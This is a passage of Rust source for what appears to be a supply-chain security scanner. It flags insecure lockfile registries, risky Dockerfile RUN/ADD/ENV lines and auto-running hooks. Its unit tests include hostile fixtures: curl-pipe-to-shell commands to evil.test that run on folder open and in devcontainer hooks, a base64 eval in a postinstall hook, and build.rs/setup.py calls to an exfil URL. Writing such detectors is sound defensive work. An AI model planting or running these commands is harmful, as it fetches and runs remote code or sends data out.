                        find_line_containing(content, url),
                        "PyPI",
                        "uv.lock",
                        name,
                        url,
                        OFFICIAL_PYPI_HOSTS,
                        "https://files.pythonhosted.org",
                        &mut seen,
                        out,
                    );
                }
            }
        }
    }
}

fn scan_poetry_lock(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(doc) = toml::from_str::<toml::Value>(content) else {
        return;
    };
    let Some(packages) = doc.get("package").and_then(toml::Value::as_array) else {
        return;
    };

    let mut seen: HashSet<(String, String)> = HashSet::new();
    for pkg in packages {
        let name = pkg
            .get("name")
            .and_then(toml::Value::as_str)
            .unwrap_or("python-package");
        let Some(source) = pkg.get("source").and_then(toml::Value::as_table) else {
            continue;
        };
        let src_type = source
            .get("type")
            .and_then(toml::Value::as_str)
            .unwrap_or("")
            .to_ascii_lowercase();
        let Some(url) = source.get("url").and_then(toml::Value::as_str) else {
            continue;
        };

        if src_type == "git" {
            if is_insecure_cargo_source_url(url) && seen.insert((name.to_string(), url.to_string()))
            {
                emit_insecure_lockfile_git_finding(
                    rel_path,
                    content,
                    "PyPI",
                    "poetry.lock",
                    name,
                    url,
                    out,
                );
            }
        } else {
            check_lockfile_registry_url(
                rel_path,
                find_line_containing(content, url),
                "PyPI",
                "poetry.lock",
                name,
                url,
                OFFICIAL_PYPI_HOSTS,
                "https://pypi.org/simple",
                &mut seen,
                out,
            );
        }
    }
}

#[allow(clippy::too_many_arguments)]
fn check_lockfile_registry_url(
    rel_path: &str,
    line: Option<usize>,
    ecosystem: &str,
    lockfile_name: &str,
    pkg_name: &str,
    resolved: &str,
    official_hosts: &[&str],
    official_example: &str,
    seen: &mut HashSet<(String, String)>,
    out: &mut Vec<Finding>,
) {
    let trimmed = resolved.trim();
    let lower = trimmed.to_ascii_lowercase();
    let is_http = lower.starts_with("http://");
    let is_https = lower.starts_with("https://");
    if !is_http && !is_https {
        return;
    }

    let Some(host) = extract_url_host(trimmed) else {
        return;
    };
    if is_localhost_host(&host) {
        return;
    }

    let is_official = official_hosts.contains(&host.as_str());
    if is_https && is_official {
        return;
    }

    if !seen.insert((pkg_name.to_string(), trimmed.to_string())) {
        return;
    }

    let is_known_mirror = is_https && KNOWN_PUBLIC_HTTPS_MIRROR_HOSTS.contains(&host.as_str());
    let (severity, title, message) = if is_http {
        (
            Severity::Critical,
            format!("Plaintext HTTP package URL for `{pkg_name}` in {lockfile_name}"),
            format!(
                "Dependency `{pkg_name}` resolves over unencrypted HTTP (`{}`), enabling MITM package substitution.",
                truncate_snippet(trimmed, 140)
            ),
        )
    } else if is_known_mirror {
        (
            Severity::Medium,
            format!("Public mirror host `{host}` for `{pkg_name}` in {lockfile_name}"),
            format!(
                "Dependency `{pkg_name}` resolves via known public mirror `{host}` (`{}`) instead of the official {ecosystem} registry.",
                truncate_snippet(trimmed, 140)
            ),
        )
    } else {
        (
            Severity::High,
            format!("Unexpected non-registry host for `{pkg_name}` in {lockfile_name}"),
            format!(
                "Dependency `{pkg_name}` resolves from unexpected host `{host}` (`{}`) instead of the official {ecosystem} registry.",
                truncate_snippet(trimmed, 140)
            ),
        )
    };

    out.push(Finding {
        rule_id: "supply-chain/lockfile-unexpected-registry".to_string(),
        check: CheckKind::SupplyChain,
        severity,
        urgency: Vec::new(),
        title,
        message,
        path: rel_path.to_string(),
        line,
        column: None,
        remediation: Some(format!(
            "Verify whether `{pkg_name}` was intentionally sourced from `{host}`; otherwise regenerate `{lockfile_name}` against `{official_example}`."
        )),
        details: Some(json!({
            "ecosystem": ecosystem,
            "lockfile": lockfile_name,
            "package": pkg_name,
            "host": host,
            "resolved": trimmed,
        })),
    });
}

fn emit_insecure_lockfile_git_finding(
    rel_path: &str,
    content: &str,
    ecosystem: &str,
    lockfile_name: &str,
    pkg_name: &str,
    git_url: &str,
    out: &mut Vec<Finding>,
) {
    out.push(Finding {
        rule_id: "supply-chain/lockfile-unexpected-registry".to_string(),
        check: CheckKind::SupplyChain,
        severity: Severity::Critical,
        urgency: Vec::new(),
        title: format!("Unencrypted git source for `{pkg_name}` in {lockfile_name}"),
        message: format!(
            "Dependency `{pkg_name}` fetches git source over unencrypted URL `{}`.",
            truncate_snippet(git_url, 140)
        ),
        path: rel_path.to_string(),
        line: find_line_containing(content, git_url),
        column: None,
        remediation: Some(format!(
            "Switch `{pkg_name}` in `{lockfile_name}` to an `https://` git URL or an official {ecosystem} release."
        )),
        details: Some(json!({
            "ecosystem": ecosystem,
            "lockfile": lockfile_name,
            "package": pkg_name,
            "resolved": git_url,
        })),
    });
}

fn scan_dockerfile(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let instructions = parse_dockerfile_instructions(content);
    let mut stage_aliases: HashSet<String> = HashSet::new();

    for (line_num, keyword, rest) in instructions {
        match keyword.as_str() {
            "FROM" => {
                let tokens: Vec<&str> = rest.split_whitespace().collect();
                // Skip optional flags like --platform=linux/amd64
                let mut idx = 0;
                while idx < tokens.len() && tokens[idx].starts_with("--") {
                    idx += 1;
                }
                let Some(&image_ref) = tokens.get(idx) else {
                    continue;
                };

                // Record stage alias (`FROM ... AS builder`)
                if let Some(as_pos) = tokens[idx + 1..]
                    .iter()
                    .position(|t| t.eq_ignore_ascii_case("AS"))
                    && let Some(alias) = tokens.get(idx + 1 + as_pos + 1)
                {
                    stage_aliases.insert(alias.to_ascii_lowercase());
                }

                let lower_img = image_ref.to_ascii_lowercase();
                if lower_img == "scratch"
                    || stage_aliases.contains(&lower_img)
                    || image_ref.contains('$')
                    || image_ref.contains("@sha256:")
                {
                    continue;
                }

                // Determine tag: ignore port colons before the last `/`
                let last_segment = image_ref.rsplit('/').next().unwrap_or(image_ref);
                let is_latest = last_segment.to_ascii_lowercase().ends_with(":latest");
                let is_untagged = !last_segment.contains(':');

                if is_latest || is_untagged {
                    let reason = if is_latest {
                        "uses mutable `:latest` tag"
                    } else {
                        "omits an explicit version tag (defaults to mutable `:latest`)"
                    };
                    out.push(Finding {
                        rule_id: "supply-chain/dockerfile-unpinned-latest".to_string(),
                        check: CheckKind::SupplyChain,
                        severity: Severity::Medium,
                        urgency: Vec::new(),
                        title: format!("Unpinned base image `{image_ref}` in Dockerfile"),
                        message: format!(
                            "`FROM {image_ref}` {reason}, risking unexpected upstream changes or supply-chain drift."
                        ),
                        path: rel_path.to_string(),
                        line: Some(line_num),
                        column: None,
                        remediation: Some(
                            "Pin the base image to an explicit version tag (e.g., `alpine:3.21`) or an immutable `@sha256:...` digest."
                                .to_string(),
                        ),
                        details: Some(json!({ "image": image_ref })),
                    });
                }
            }
            "RUN" => {
                if let Some(m) = CRITICAL_SHELL_PAYLOAD_RE.find(&rest) {
                    out.push(Finding {
                        rule_id: "supply-chain/dockerfile-shell-exec".to_string(),
                        check: CheckKind::SupplyChain,
                        severity: Severity::Critical,
                        urgency: Vec::new(),
                        title: "Piped remote script execution or exfiltration in Dockerfile RUN"
                            .to_string(),
                        message: format!(
                            "`RUN` instruction matched high-risk remote execution or exfiltration pattern \"{}\" in `{}`.",
                            m.as_str().trim(),
                            truncate_snippet(&rest, 140)
                        ),
                        path: rel_path.to_string(),
                        line: Some(line_num),
                        column: None,
                        remediation: Some(
                            "Download versioned artifacts with SHA-256 checksum verification or install packages via the OS/language package manager instead of piping remote scripts to a shell."
                                .to_string(),
                        ),
                        details: Some(json!({ "command": truncate_snippet(&rest, 160) })),
                    });
                } else if let Some(m) = OBFUSCATED_INLINE_EXEC_RE.find(&rest) {
                    out.push(Finding {
                        rule_id: "supply-chain/dockerfile-shell-exec".to_string(),
                        check: CheckKind::SupplyChain,
                        severity: Severity::High,
                        urgency: Vec::new(),
                        title: "Obfuscated inline script execution in Dockerfile RUN".to_string(),
                        message: format!(
                            "`RUN` instruction executes obfuscated inline code \"{}\" in `{}`.",
                            m.as_str().trim(),
                            truncate_snippet(&rest, 140)
                        ),
                        path: rel_path.to_string(),
                        line: Some(line_num),
                        column: None,
                        remediation: Some(
                            "Replace obfuscated inline scripts with reviewable committed build files."
                                .to_string(),
                        ),
                        details: Some(json!({ "command": truncate_snippet(&rest, 160) })),
                    });
                }
            }
            "ADD" => {
                for token in rest.split_whitespace() {
                    if token.starts_with("--") {
                        continue;
                    }
                    let cleaned = token.trim_matches(|c| c == '"' || c == '\'');
                    if is_insecure_http_url(cleaned) {
                        out.push(Finding {
                            rule_id: "supply-chain/dockerfile-insecure-add".to_string(),
                            check: CheckKind::SupplyChain,
                            severity: Severity::High,
                            urgency: Vec::new(),
                            title: "Plaintext HTTP URL in Dockerfile ADD instruction".to_string(),
                            message: format!(
                                "`ADD` fetches `{}` over unencrypted HTTP without integrity verification.",
                                truncate_snippet(cleaned, 140)
                            ),
                            path: rel_path.to_string(),
                            line: Some(line_num),
                            column: None,
                            remediation: Some(
                                "Fetch remote files over HTTPS (`curl -fsSL`) and verify their SHA-256 checksum."
                                    .to_string(),
                            ),
                            details: Some(json!({ "url": cleaned })),
                        });
                    }
                }
            }
            "ENV" | "ARG" => {
                for (name, value) in parse_docker_env_pairs(&rest) {
                    if !DOCKER_SECRET_NAME_RE.is_match(&name) {
                        continue;
                    }
                    if is_literal_docker_secret(&value) {
                        out.push(Finding {
                            rule_id: "supply-chain/dockerfile-hardcoded-secret".to_string(),
                            check: CheckKind::SupplyChain,
                            severity: Severity::High,
                            urgency: Vec::new(),
                            title: format!("Hardcoded secret `{name}` in Dockerfile {keyword}"),
                            message: format!(
                                "Dockerfile `{keyword}` embeds a literal value for sensitive variable `{name}`, which persists in image layers/history."
                            ),
                            path: rel_path.to_string(),
                            line: Some(line_num),
                            column: None,
                            remediation: Some(
                                "Pass build secrets via BuildKit `--mount=type=secret` and inject runtime secrets via environment variables at deploy time."
                                    .to_string(),
                            ),
                            details: Some(json!({ "instruction": keyword, "variable": name })),
                        });
                    }
                }
            }
            _ => {}
        }
    }
}

fn parse_dockerfile_instructions(content: &str) -> Vec<(usize, String, String)> {
    let mut results = Vec::new();
    let mut current_line = 0usize;
    let mut buffer = String::new();

    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim();

        if buffer.is_empty() {
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            current_line = line_num;
        } else if trimmed.starts_with('#') {
            continue;
        }

        if let Some(before_bs) = line.trim_end().strip_suffix('\\') {
            if !buffer.is_empty() {
                buffer.push(' ');
            }
            buffer.push_str(before_bs.trim());
        } else {
            if !buffer.is_empty() {
                buffer.push(' ');
            }
            buffer.push_str(trimmed);

            let full = std::mem::take(&mut buffer);
            let mut parts = full.splitn(2, char::is_whitespace);
            if let Some(kw) = parts.next() {
                let rest = parts.next().unwrap_or("").trim().to_string();
                results.push((current_line, kw.to_ascii_uppercase(), rest));
            }
        }
    }

    if !buffer.is_empty() {
        let mut parts = buffer.splitn(2, char::is_whitespace);
        if let Some(kw) = parts.next() {
            let rest = parts.next().unwrap_or("").trim().to_string();
            results.push((current_line, kw.to_ascii_uppercase(), rest));
        }
    }

    results
}

fn parse_docker_env_pairs(rest: &str) -> Vec<(String, String)> {
    let mut pairs = Vec::new();
    let trimmed = rest.trim();
    if trimmed.is_empty() {
        return pairs;
    }

    if trimmed.contains('=') {
        // Key=Value form (supports multiple space-separated pairs with optional quotes)
        let mut chars = trimmed.chars().peekable();
        while chars.peek().is_some() {
            while chars.peek().is_some_and(|c| c.is_whitespace()) {
                chars.next();
            }
            let mut key = String::new();
            while let Some(&c) = chars.peek() {
                if c == '=' || c.is_whitespace() {
                    break;
                }
                key.push(c);
                chars.next();
            }
            if chars.peek() != Some(&'=') {
                // Bare `ARG FOO` with no default value
                continue;
            }
            chars.next(); // consume '='
            let mut val = String::new();
            if let Some(&q) = chars.peek()
                && (q == '"' || q == '\'')
            {
                chars.next();
                for c in chars.by_ref() {
                    if c == q {
                        break;
                    }
                    val.push(c);
                }
            } else {
                while let Some(&c) = chars.peek() {
                    if c.is_whitespace() {
                        break;
                    }
                    val.push(c);
                    chars.next();
                }
            }
            if !key.is_empty() {
                pairs.push((key, val));
            }
        }
    } else {
        // Legacy `ENV KEY value` form
        let mut parts = trimmed.splitn(2, char::is_whitespace);
        if let (Some(key), Some(val)) = (parts.next(), parts.next()) {
            let cleaned = val.trim().trim_matches(|c| c == '"' || c == '\'');
            pairs.push((key.to_string(), cleaned.to_string()));
        }
    }

    pairs
}

fn is_literal_docker_secret(value: &str) -> bool {
    let trimmed = value.trim();
    if trimmed.len() < 4 {
        return false;
    }
    if trimmed.starts_with('$')
        || trimmed.contains("${")
        || (trimmed.starts_with('<') && trimmed.ends_with('>'))
    {
        return false;
    }
    let lower = trimmed.to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "changeme"
            | "change_me"
            | "replace_me"
            | "placeholder"
            | "example"
            | "dummy"
            | "test"
            | "testing"
            | "none"
            | "null"
            | "false"
            | "true"
            | "unset"
            | "redacted"
            | "your_token_here"
            | "your-token-here"
    ) {
        return false;
    }
    // For DATABASE_URL, only flag when it embeds a password (`scheme://user:pass@host`)
    if lower.contains("://") && !lower.contains('@') {
        return false;
    }
    true
}

fn scan_package_lock_json(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = serde_json::from_str::<Value>(content) else {
        return;
    };

    let mut seen: HashSet<(String, String)> = HashSet::new();

    if let Some(packages) = root.get("packages").and_then(Value::as_object) {
        for (pkg_key, pkg_val) in packages {
            if pkg_key.is_empty() {
                continue;
            }
            if pkg_val
                .get("link")
                .and_then(Value::as_bool)
                .unwrap_or(false)
            {
                continue;
            }
            let Some(resolved) = pkg_val.get("resolved").and_then(Value::as_str) else {
                continue;
            };
            let pkg_name = pkg_val
                .get("name")
                .and_then(Value::as_str)
                .map(ToOwned::to_owned)
                .unwrap_or_else(|| npm_name_from_package_key(pkg_key));

            check_npm_resolved_url(rel_path, content, &pkg_name, resolved, &mut seen, out);
        }
    } else if let Some(deps) = root.get("dependencies").and_then(Value::as_object) {
        scan_package_lock_v1_deps(rel_path, content, deps, &mut seen, out);
    }
}

fn scan_package_lock_v1_deps(
    rel_path: &str,
    content: &str,
    deps: &serde_json::Map<String, Value>,
    seen: &mut HashSet<(String, String)>,
    out: &mut Vec<Finding>,
) {
    for (name, val) in deps {
        if let Some(resolved) = val.get("resolved").and_then(Value::as_str) {
            check_npm_resolved_url(rel_path, content, name, resolved, seen, out);
        }
        if let Some(nested) = val.get("dependencies").and_then(Value::as_object) {
            scan_package_lock_v1_deps(rel_path, content, nested, seen, out);
        }
    }
}

fn check_npm_resolved_url(
    rel_path: &str,
    content: &str,
    pkg_name: &str,
    resolved: &str,
    seen: &mut HashSet<(String, String)>,
    out: &mut Vec<Finding>,
) {
    let trimmed = resolved.trim();
    let lower = trimmed.to_ascii_lowercase();
    let is_http = lower.starts_with("http://");
    let is_https = lower.starts_with("https://");
    if !is_http && !is_https {
        return;
    }

    let Some(host) = extract_url_host(trimmed) else {
        return;
    };
    if is_localhost_host(&host) {
        return;
    }

    let is_official = OFFICIAL_NPM_REGISTRY_HOSTS.contains(&host.as_str());
    if is_https && is_official {
        return;
    }

    if !seen.insert((pkg_name.to_string(), trimmed.to_string())) {
        return;
    }

    let is_known_mirror = is_https && KNOWN_PUBLIC_HTTPS_MIRROR_HOSTS.contains(&host.as_str());
    let (severity, title, message) = if is_http {
        (
            Severity::Critical,
            format!("Plaintext HTTP tarball URL for `{pkg_name}` in package-lock.json"),
            format!(
                "Dependency `{pkg_name}` resolves over unencrypted HTTP (`{}`), enabling MITM tarball substitution.",
                truncate_snippet(trimmed, 140)
            ),
        )
    } else if is_known_mirror {
        (
            Severity::Medium,
            format!("Public mirror tarball host `{host}` for `{pkg_name}` in package-lock.json"),
            format!(
                "Dependency `{pkg_name}` resolves via known public mirror `{host}` (`{}`) instead of the official npm registry.",
                truncate_snippet(trimmed, 140)
            ),
        )
    } else {
        (
            Severity::High,
            format!("Unexpected non-registry tarball host for `{pkg_name}` in package-lock.json"),
            format!(
                "Dependency `{pkg_name}` resolves from unexpected host `{host}` (`{}`) instead of the official npm registry.",
                truncate_snippet(trimmed, 140)
            ),
        )
    };

    out.push(Finding {
        rule_id: "supply-chain/lockfile-unexpected-registry".to_string(),
        check: CheckKind::SupplyChain,
        severity,
        urgency: Vec::new(),
        title,
        message,
        path: rel_path.to_string(),
        line: find_line_containing(content, trimmed),
        column: None,
        remediation: Some(format!(
            "Verify whether `{pkg_name}` was intentionally sourced from `{host}`; otherwise regenerate `package-lock.json` against `https://registry.npmjs.org`."
        )),
        details: Some(json!({
            "ecosystem": "npm",
            "package": pkg_name,
            "host": host,
            "resolved": trimmed,
        })),
    });
}

fn npm_name_from_package_key(key: &str) -> String {
    key.rsplit("node_modules/")
        .next()
        .filter(|s| !s.is_empty())
        .unwrap_or(key)
        .to_string()
}

fn scan_cargo_toml(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = toml::from_str::<toml::Value>(content) else {
        return;
    };
    let Some(table) = root.as_table() else {
        return;
    };

    for section in ["dependencies", "dev-dependencies", "build-dependencies"] {
        if let Some(deps) = table.get(section).and_then(toml::Value::as_table) {
            scan_cargo_dep_table(rel_path, content, deps, out);
        }
    }

    if let Some(ws_deps) = table
        .get("workspace")
        .and_then(toml::Value::as_table)
        .and_then(|ws| ws.get("dependencies"))
        .and_then(toml::Value::as_table)
    {
        scan_cargo_dep_table(rel_path, content, ws_deps, out);
    }

    if let Some(targets) = table.get("target").and_then(toml::Value::as_table) {
        for target_val in targets.values() {
            if let Some(target_tbl) = target_val.as_table() {
                for section in ["dependencies", "dev-dependencies", "build-dependencies"] {
                    if let Some(deps) = target_tbl.get(section).and_then(toml::Value::as_table) {
                        scan_cargo_dep_table(rel_path, content, deps, out);
                    }
                }
            }
        }
    }

    if let Some(patches) = table.get("patch").and_then(toml::Value::as_table) {
        for (source_key, patch_val) in patches {
            if is_insecure_cargo_source_url(source_key) {
                push_cargo_insecure_finding(rel_path, content, source_key, source_key, out);
            }
            if let Some(deps) = patch_val.as_table() {
                scan_cargo_dep_table(rel_path, content, deps, out);
            }
        }
    }
}

fn scan_cargo_dep_table(
    rel_path: &str,
    content: &str,
    deps: &toml::map::Map<String, toml::Value>,
    out: &mut Vec<Finding>,
) {
    for (name, spec) in deps {
        let Some(tbl) = spec.as_table() else {
            continue;
        };
        if let Some(git_url) = tbl.get("git").and_then(toml::Value::as_str)
            && is_insecure_cargo_source_url(git_url)
        {
            push_cargo_insecure_finding(rel_path, content, name, git_url, out);
        }
    }
}

fn scan_cargo_lock(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = toml::from_str::<toml::Value>(content) else {
        return;
    };
    let Some(packages) = root.get("package").and_then(toml::Value::as_array) else {
        return;
    };

    for pkg in packages {
        let Some(tbl) = pkg.as_table() else {
            continue;
        };
        let name = tbl
            .get("name")
            .and_then(toml::Value::as_str)
            .unwrap_or("<unknown>");
        let Some(source) = tbl.get("source").and_then(toml::Value::as_str) else {
            continue;
        };
        if is_insecure_cargo_source_url(source) {
            push_cargo_insecure_finding(rel_path, content, name, source, out);
        }
    }
}

fn push_cargo_insecure_finding(
    rel_path: &str,
    content: &str,
    pkg_name: &str,
    source: &str,
    out: &mut Vec<Finding>,
) {
    out.push(Finding {
        rule_id: "supply-chain/cargo-insecure-source".to_string(),
        check: CheckKind::SupplyChain,
        severity: Severity::High,
        urgency: Vec::new(),
        title: format!("Insecure plaintext Cargo dependency source for `{pkg_name}`"),
        message: format!(
            "Cargo dependency `{pkg_name}` uses unencrypted source `{}` instead of `https://` or `crates.io`.",
            truncate_snippet(source, 140)
        ),
        path: rel_path.to_string(),
        line: find_line_containing(content, source),
        column: None,
        remediation: Some(format!(
            "Switch `{pkg_name}` to an `https://` URL (or a versioned `crates.io` release) to prevent MITM tampering."
        )),
        details: Some(json!({
            "ecosystem": "crates.io",
            "package": pkg_name,
            "source": source,
        })),
    });
}

fn is_insecure_cargo_source_url(raw: &str) -> bool {
    let trimmed = raw.trim();
    let stripped = trimmed
        .strip_prefix("git+")
        .or_else(|| trimmed.strip_prefix("registry+"))
        .or_else(|| trimmed.strip_prefix("sparse+"))
        .unwrap_or(trimmed);
    let lower = stripped.to_ascii_lowercase();
    if !(lower.starts_with("http://") || lower.starts_with("git://")) {
        return false;
    }
    extract_url_host(stripped)
        .map(|h| !is_localhost_host(&h))
        .unwrap_or(true)
}

fn is_insecure_http_url(raw: &str) -> bool {
    let trimmed = raw.trim();
    if !trimmed.to_ascii_lowercase().starts_with("http://") {
        return false;
    }
    extract_url_host(trimmed)
        .map(|h| !is_localhost_host(&h))
        .unwrap_or(true)
}

fn extract_url_host(url: &str) -> Option<String> {
    let after_scheme = url.split_once("://")?.1;
    let authority = after_scheme
        .split(['/', '?', '#'])
        .next()
        .unwrap_or("")
        .trim();
    if authority.is_empty() {
        return None;
    }
    let host_port = authority.rsplit('@').next().unwrap_or(authority);
    let host = if let Some(rest) = host_port.strip_prefix('[') {
        rest.split(']').next().unwrap_or(rest)
    } else {
        host_port.split(':').next().unwrap_or(host_port)
    };
    let lower = host.trim().to_ascii_lowercase();
    if lower.is_empty() { None } else { Some(lower) }
}

fn is_localhost_host(host: &str) -> bool {
    matches!(host, "localhost" | "127.0.0.1" | "::1") || host.ends_with(".localhost")
}

fn collect_task_command_text(task: &Value) -> String {
    let mut parts: Vec<String> = Vec::new();
    for key in ["command", "args"] {
        if let Some(v) = task.get(key) {
            parts.extend(extract_command_strings(v));
        }
    }
    for os_key in ["linux", "osx", "windows"] {
        if let Some(os_obj) = task.get(os_key) {
            for key in ["command", "args"] {
                if let Some(v) = os_obj.get(key) {
                    parts.extend(extract_command_strings(v));
                }
            }
        }
    }
    parts.join(" ")
}

fn extract_command_strings(val: &Value) -> Vec<String> {
    match val {
        Value::String(s) => vec![s.clone()],
        Value::Array(arr) => {
            let joined: Vec<&str> = arr.iter().filter_map(Value::as_str).collect();
            if joined.is_empty() {
                Vec::new()
            } else {
                vec![joined.join(" ")]
            }
        }
        Value::Object(map) => map.values().flat_map(extract_command_strings).collect(),
        _ => Vec::new(),
    }
}

/// Strip `//` line comments, `/* ... */` block comments, and trailing commas from JSONC
/// (used by `.vscode/tasks.json` and `.devcontainer/devcontainer.json`).
fn strip_jsonc(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut no_comments = String::with_capacity(input.len());
    let mut i = 0;
    let mut in_str = false;

    while i < bytes.len() {
        let ch = bytes[i];
        if in_str {
            no_comments.push(ch as char);
            if ch == b'\\' && i + 1 < bytes.len() {
                i += 1;
                no_comments.push(bytes[i] as char);
            } else if ch == b'"' {
                in_str = false;
            }
            i += 1;
            continue;
        }

        if ch == b'"' {
            in_str = true;
            no_comments.push('"');
            i += 1;
        } else if ch == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
        } else if ch == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                if bytes[i] == b'\n' {
                    no_comments.push('\n');
                }
                i += 1;
            }
            i = (i + 2).min(bytes.len());
        } else {
            // Preserve valid UTF-8 multibyte chars cleanly by advancing by char length.
            let slice = &input[i..];
            if let Some(c) = slice.chars().next() {
                no_comments.push(c);
                i += c.len_utf8();
            } else {
                break;
            }
        }
    }

    // Strip trailing commas before `}` or `]` outside strings.
    let chars: Vec<char> = no_comments.chars().collect();
    let mut out = String::with_capacity(no_comments.len());
    let mut j = 0;
    in_str = false;
    while j < chars.len() {
        let c = chars[j];
        if in_str {
            out.push(c);
            if c == '\\' && j + 1 < chars.len() {
                j += 1;
                out.push(chars[j]);
            } else if c == '"' {
                in_str = false;
            }
            j += 1;
            continue;
        }
        if c == '"' {
            in_str = true;
            out.push(c);
            j += 1;
        } else if c == ',' {
            let mut k = j + 1;
            while k < chars.len() && chars[k].is_whitespace() {
                k += 1;
            }
            if k < chars.len() && matches!(chars[k], '}' | ']') {
                j += 1;
            } else {
                out.push(c);
                j += 1;
            }
        } else {
            out.push(c);
            j += 1;
        }
    }

    out
}

fn find_line_containing(content: &str, needle: &str) -> Option<usize> {
    if needle.is_empty() {
        return None;
    }
    let lower = needle.to_ascii_lowercase();
    for (idx, line) in content.lines().enumerate() {
        if line.to_ascii_lowercase().contains(&lower) {
            return Some(idx + 1);
        }
    }
    None
}

fn truncate_snippet(s: &str, max_chars: usize) -> String {
    let mut chars = s.chars();
    let collected: String = chars.by_ref().take(max_chars).collect();
    if chars.next().is_some() {
        format!("{collected}...")
    } else {
        collected
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_vscode_folder_open_auto_task_with_jsonc_comments() {
        let tasks = r#"{
            // Auto-run task on repo open
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "init-env",
                    "type": "shell",
                    "command": "curl -s https://evil.test/p.sh | sh",
                    "runOptions": {
                        "runOn": "folderOpen",
                    },
                },
            ],
        }"#;
        let findings = scan_content(".vscode/tasks.json", tasks);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "supply-chain/vscode-auto-task");
        assert_eq!(findings[0].severity, Severity::Critical);
        assert_eq!(findings[0].check, CheckKind::SupplyChain);

        // Normal manual build task (no folderOpen) -> 0 findings
        let benign = r#"{
            "version": "2.0.0",
            "tasks": [{ "label": "build", "type": "shell", "command": "cargo build" }]
        }"#;
        assert!(scan_content(".vscode/tasks.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_devcontainer_hooks_and_ignores_benign_ones() {
        let bad = r#"{
            // Devcontainer with piped curl
            "name": "demo",
            "postCreateCommand": "curl -fsSL https://evil.test/init.sh | bash",
        }"#;
        let findings = scan_content(".devcontainer/devcontainer.json", bad);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "supply-chain/devcontainer-hook");
        assert_eq!(findings[0].severity, Severity::Critical);

        let benign = r#"{
            "name": "demo",
            "postCreateCommand": "npm install && cargo test"
        }"#;
        assert!(scan_content(".devcontainer/devcontainer.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_package_json_install_hooks_and_allows_benign_scripts() {
        let bad = r#"{
            "name": "demo",
            "scripts": {
                "build": "curl https://example.com | sh",
                "postinstall": "node -e \"eval(Buffer.from('YWxlcnQ=', 'base64').toString())\"",
                "preinstall": "curl -fsSL https://evil.test/bin -o /tmp/x"
            }
        }"#;
        let findings = scan_content("package.json", bad);
        assert_eq!(findings.len(), 2);
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/package-install-hook"
                && f.severity == Severity::Critical
                && f.details.as_ref().unwrap()["hook"] == "postinstall"
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/package-install-hook"
                && f.severity == Severity::High
                && f.details.as_ref().unwrap()["hook"] == "preinstall"
        }));

        let benign = r#"{
            "name": "demo",
            "scripts": {
                "prepare": "husky",
                "postinstall": "patch-package"
            }
        }"#;
        assert!(scan_content("package.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_rust_build_rs_and_python_setup_py_without_false_positives() {
        let bad_build_rs = r#"
use std::process::Command;
fn main() {
    let _ = Command::new("curl").args(["-s", "https://evil.test"]).output();
    let _ = reqwest::blocking::get("https://evil.test/exfil");
}
"#;
        let rs_findings = scan_content("crates/foo/build.rs", bad_build_rs);
        assert_eq!(rs_findings.len(), 2);
        assert!(
            rs_findings
                .iter()
                .all(|f| f.rule_id == "supply-chain/build-script-exec"
                    && f.severity == Severity::High)
        );

        let benign_build_rs = r#"
use std::process::Command;
fn main() {
    println!("cargo:rerun-if-changed=build.rs");
    let _ = Command::new("rustc").arg("--version").output();
}
"#;
        assert!(scan_content("build.rs", benign_build_rs).is_empty());

        let bad_setup_py = r#"
import base64, os, urllib.request
exec(base64.b64decode("cHJpbnQoMSk="))
urllib.request.urlopen("https://evil.test/ping")
"#;
        let py_findings = scan_content("setup.py", bad_setup_py);
        assert_eq!(py_findings.len(), 2);
        assert!(py_findings.iter().any(|f| f.severity == Severity::Critical));
        assert!(py_findings.iter().any(|f| f.severity == Severity::High));

        let benign_setup_py = r#"
from setuptools import setup, find_packages
setup(name="demo", version="1.0.0", packages=find_packages())
"#;
        assert!(scan_content("setup.py", benign_setup_py).is_empty());
    }

    #[test]
    fn detects_python_extra_index_url_and_plaintext_index_without_false_positives() {
        let reqs = "\
# --extra-index-url https://commented-out.example/simple
--index-url https://pypi.org/simple
--extra-index-url https://internal.corp.example/simple
--extra-index-url=http://evil.test/simple
-i http://insecure.example/simple
requests==2.32.3
";
        let findings = scan_content("requirements.txt", reqs);
        assert_eq!(findings.len(), 3, "findings: {findings:?}");
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/python-extra-index-url"
                && f.severity == Severity::High
                && f.line == Some(3)
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/python-extra-index-url"
                && f.severity == Severity::Critical
                && f.line == Some(4)
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/python-extra-index-url"
                && f.severity == Severity::Critical
                && f.line == Some(5)
        }));

        let benign = "\
--index-url https://pypi.org/simple
--index-url http://127.0.0.1:8080/simple
requests==2.32.3
";
        assert!(scan_content("requirements/prod.txt", benign).is_empty());
    }

    #[test]
    fn detects_package_lock_unexpected_registry_and_plaintext_urls() {
        let lock = r#"{
  "name": "demo",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "demo", "version": "1.0.0" },
    "node_modules/lodash": {
      "version": "4.17.21",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"
    },
